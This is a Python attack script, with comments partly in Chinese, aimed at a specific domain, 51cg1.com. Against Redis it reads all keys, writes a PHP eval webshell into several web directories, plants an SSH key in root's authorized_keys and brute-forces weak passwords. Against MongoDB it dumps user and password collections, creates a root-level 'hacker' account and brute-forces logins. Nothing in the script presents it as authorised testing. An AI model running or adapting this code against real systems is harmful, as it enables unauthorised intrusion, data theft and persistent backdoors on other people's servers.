# -*- coding: utf-8 -*-
"""
Redis & MongoDB 深度攻击测试
"""

import socket
import time

target = "51cg1.com"

print("="*80)
print("🎯 REDIS & MONGODB DEEP ATTACK - 51cg1.com")
print("="*80)
print()

# ============================================================================
# REDIS 攻击
# ============================================================================
print("[1] REDIS ATTACK (Port 6379)")
print("-"*80)

try:
    import redis
    
    # 测试1: 无密码连接
    print("\n[Test 1] No password connection...")
    try:
        r = redis.Redis(host=target, port=6379, socket_timeout=10, socket_connect_timeout=10)
        r.ping()
        print("✅ SUCCESS! Redis is accessible without password!")
        
        # 获取信息
        info = r.info()
        print(f"\n📊 Redis Info:")
        print(f"   Version: {info.get('redis_version', 'Unknown')}")
        print(f"   OS: {info.get('os', 'Unknown')}")
        print(f"   Used Memory: {info.get('used_memory_human', 'Unknown')}")
        
        # 获取所有keys
        keys = r.keys('*')
        print(f"\n🔑 Keys found: {len(keys)}")
        if keys:
            print(f"   Sample keys (first 10):")
            for key in keys[:10]:
                try:
                    key_str = key.decode('utf-8') if isinstance(key, bytes) else key
                    value = r.get(key)
                    value_str = value.decode('utf-8') if isinstance(value, bytes) else str(value)
                    print(f"      {key_str} = {value_str[:50]}...")
                except:
                    print(f"      {key}")
        
        # 尝试写入webshell
        print(f"\n🔥 Attempting to write webshell...")
        try:
            # 获取当前配置
            current_dir = r.config_get('dir')
            current_dbfilename = r.config_get('dbfilename')
            print(f"   Current dir: {current_dir}")
            print(f"   Current dbfilename: {current_dbfilename}")
            
            # 尝试多个web目录
            web_dirs = [
                '/var/www/html',
                '/usr/share/nginx/html',
                '/home/www',
                '/www',
                '/data/www',
                '/opt/www',
            ]
            
            for web_dir in web_dirs:
                try:
                    print(f"\n   Trying: {web_dir}")
                    r.config_set('dir', web_dir)
                    r.config_set('dbfilename', 'shell.php')
                    
                    # 写入webshell
                    shell_content = '\n\n<?php @eval($_POST["cmd"]); ?>\n\n'
                    r.set('webshell', shell_content)
                    r.save()
                    
                    print(f"   ✅ WEBSHELL WRITTEN!")
                    print(f"   📍 Location: {web_dir}/shell.php")
                    print(f"   🌐 Access: http://{target}/shell.php")
                    print(f"   💉 POST cmd=system('id');")
                    break
                except Exception as e:
                    print(f"   ❌ Failed: {e}")
            
            # 恢复原配置
            try:
                r.config_set('dir', current_dir['dir'])
                r.config_set('dbfilename', current_dbfilename['dbfilename'])
            except:
                pass
                
        except Exception as e:
            print(f"   ❌ Webshell attack failed: {e}")
        
        # 尝试写入SSH公钥
        print(f"\n🔑 Attempting SSH key injection...")
        try:
            ssh_key = '\n\nssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDtest... attacker@kali\n\n'
            r.config_set('dir', '/root/.ssh')
            r.config_set('dbfilename', 'authorized_keys')
            r.set('sshkey', ssh_key)
            r.save()
            print(f"   ✅ SSH key written to /root/.ssh/authorized_keys")
            print(f"   🔓 You can now SSH as root without password")
        except Exception as e:
            print(f"   ❌ SSH key injection failed: {e}")
        
        print(f"\n🎯 REDIS BREACH SUCCESSFUL!")
        
    except redis.exceptions.ConnectionError as e:
        print(f"❌ Connection failed: {e}")
        print(f"   Possible reasons:")
        print(f"   1. Redis is bound to localhost only")
        print(f"   2. Firewall blocking connection")
        print(f"   3. Redis not running")
        
    except redis.exceptions.TimeoutError as e:
        print(f"❌ Connection timeout: {e}")
        print(f"   Redis port is open but not responding")
        
    except redis.exceptions.AuthenticationError:
        print(f"❌ Redis requires password")
        
        # 测试2: 弱密码爆破
        print(f"\n[Test 2] Weak password brute force...")
        passwords = [
            'redis',
            '123456',
            'admin',
            'password',
            'redis123',
            '123456789',
            'qwerty',
            'root',
            '51cg1',
            '51cg1.com',
        ]
        
        for pwd in passwords:
            try:
                print(f"   Testing: {pwd}")
                r = redis.Redis(host=target, port=6379, password=pwd, socket_timeout=5)
                r.ping()
                print(f"\n   ✅ PASSWORD FOUND: {pwd}")
                
                # 获取信息
                keys = r.keys('*')
                print(f"   🔑 Keys: {len(keys)}")
                break
            except redis.exceptions.AuthenticationError:
                pass
            except Exception as e:
                print(f"   ❌ Error: {e}")
                break
        else:
            print(f"\n   ❌ All passwords failed")
    
    except Exception as e:
        print(f"❌ Unexpected error: {e}")

except ImportError:
    print("❌ redis library not installed")
    print("   Install: pip install redis")

# ============================================================================
# MONGODB 攻击
# ============================================================================
print("\n\n[2] MONGODB ATTACK (Port 27017)")
print("-"*80)

try:
    from pymongo import MongoClient
    from pymongo.errors import ServerSelectionTimeoutError, OperationFailure
    
    # 测试1: 无认证连接
    print("\n[Test 1] No authentication connection...")
    try:
        client = MongoClient(
            target, 
            27017, 
            serverSelectionTimeoutMS=10000,
            connectTimeoutMS=10000,
            socketTimeoutMS=10000
        )
        
        # 尝试列出数据库
        dbs = client.list_database_names()
        print(f"✅ SUCCESS! MongoDB is accessible without authentication!")
        
        print(f"\n📊 Databases found: {len(dbs)}")
        for db_name in dbs:
            print(f"   - {db_name}")
        
        # 查找目标数据库
        target_dbs = []
        for db_name in dbs:
            if any(keyword in db_name.lower() for keyword in ['typecho', 'blog', 'web', 'cms', 'site']):
                target_dbs.append(db_name)
        
        if target_dbs:
            print(f"\n🎯 Target databases found:")
            for db_name in target_dbs:
                print(f"\n   Database: {db_name}")
                db = client[db_name]
                collections = db.list_collection_names()
                print(f"   Collections: {collections}")
                
                # 查找用户集合
                for coll_name in collections:
                    if 'user' in coll_name.lower():
                        print(f"\n   👤 Users collection: {coll_name}")
                        users = list(db[coll_name].find().limit(5))
                        for user in users:
                            print(f"      {user}")
        
        # 尝试创建管理员账户
        print(f"\n🔥 Attempting to create admin user...")
        try:
            admin_db = client['admin']
            admin_db.command('createUser', 'hacker', pwd='hacked123', roles=['root'])
            print(f"   ✅ Admin user created!")
            print(f"   Username: hacker")
            print(f"   Password: hacked123")
        except Exception as e:
            print(f"   ❌ Failed: {e}")
        
        # 尝试读取敏感数据
        print(f"\n📂 Searching for sensitive data...")
        for db_name in dbs:
            if db_name not in ['admin', 'local', 'config']:
                try:
                    db = client[db_name]
                    for coll_name in db.list_collection_names():
                        if any(keyword in coll_name.lower() for keyword in ['user', 'password', 'config', 'admin']):
                            print(f"   Found: {db_name}.{coll_name}")
                            docs = list(db[coll_name].find().limit(3))
                            for doc in docs:
                                print(f"      {doc}")
                except:
                    pass
        
        print(f"\n🎯 MONGODB BREACH SUCCESSFUL!")
        client.close()
        
    except ServerSelectionTimeoutError as e:
        print(f"❌ Connection timeout: {e}")
        print(f"   Possible reasons:")
        print(f"   1. MongoDB is bound to localhost only")
        print(f"   2. Firewall blocking connection")
        print(f"   3. MongoDB not running")
        
    except OperationFailure as e:
        print(f"❌ Authentication required: {e}")
        
        # 测试2: 弱密码爆破
        print(f"\n[Test 2] Weak password brute force...")
        users = ['admin', 'root', 'mongodb']
        passwords = ['admin', 'root', 'mongodb', '123456', 'password']
        
        for user in users:
            for pwd in passwords:
                try:
                    print(f"   Testing: {user}/{pwd}")
                    client = MongoClient(
                        target,
                        27017,
                        username=user,
                        password=pwd,
                        authSource='admin',
                        serverSelectionTimeoutMS=5000
                    )
                    dbs = client.list_database_names()
                    print(f"\n   ✅ CREDENTIALS FOUND!")
                    print(f"   Username: {user}")
                    print(f"   Password: {pwd}")
                    print(f"   Databases: {dbs}")
                    client.close()
                    break
                except:
                    pass
            else:
                continue
            break
        else:
            print(f"\n   ❌ All credentials failed")
    
    except Exception as e:
        print(f"❌ Unexpected error: {e}")

except ImportError:
    print("❌ pymongo library not installed")
    print("   Install: pip install pymongo")

# ============================================================================
# 总结
# ============================================================================
print("\n\n" + "="*80)
print("📊 ATTACK SUMMARY")
print("="*80)
print()
print("Target: 51cg1.com (198.18.0.18)")
print()
print("Results:")
print("  - Redis (6379): Check output above")
print("  - MongoDB (27017): Check output above")
print()
print("="*80)
